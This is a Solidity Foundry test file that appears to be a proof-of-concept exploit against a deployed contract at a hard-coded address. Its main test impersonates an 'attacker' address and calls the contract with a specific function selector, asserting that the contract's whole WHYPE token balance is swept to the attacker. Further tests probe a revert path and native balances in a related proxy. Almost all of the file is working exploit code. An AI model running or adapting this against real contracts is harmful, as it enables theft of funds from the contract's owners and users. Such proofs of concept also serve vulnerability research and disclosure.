// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;
import {Test} from "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); }
contract ApTest is Test {
  address constant LEGACY = 0x909e24e764869839e0cA8328925562a6B8C742FC;
  address constant PROXY = 0x4f4b84b42059E8CaabB211Aa8F02A9cab53A6c4e;
  address constant WHYPE = 0x5555555555555555555555555555555555555555;
  address attacker = address(0x1111111111111111111111111111111111111111);
  function test_sweep_legacy() public {
    uint256 b0 = IERC20(WHYPE).balanceOf(LEGACY);
    assertEq(b0, 1e18, "legacy WHYPE bal");
    uint256 a0 = IERC20(WHYPE).balanceOf(attacker);
    vm.prank(attacker);
    uint256 g0 = gasleft();
    (bool ok, bytes memory ret) = LEGACY.call(abi.encodeWithSelector(0xe413f48d, address(0), address(0), WHYPE, b0, 0));
    uint256 used = g0 - gasleft();
    require(ok, "call failed");
    assertEq(ret.length, 0);
    assertEq(IERC20(WHYPE).balanceOf(attacker), a0 + b0);
    assertEq(IERC20(WHYPE).balanceOf(LEGACY), 0);
    emit log_named_uint("swept_whype", b0);
    emit log_named_uint("attacker_whype_after", IERC20(WHYPE).balanceOf(attacker));
    emit log_named_uint("gas_used_call", used);
  }
  function test_negative_token0_reverts() public {
    vm.prank(attacker);
    (bool ok, bytes memory ret) = LEGACY.call(abi.encodeWithSelector(0xe413f48d, address(0), address(0), address(0), 1e18, 0));
    assertFalse(ok);
    assertEq(bytes4(ret), bytes4(0xfb7f5079));
    emit log_named_bytes("revert_data", ret);
  }
  function test_proxy_headroom() public {
    assertEq(LEGACY.balance, 0);
    assertEq(PROXY.balance, 0.01 ether);
    emit log_named_uint("proxy_native", PROXY.balance);
    emit log_named_uint("legacy_native", LEGACY.balance);
  }
}
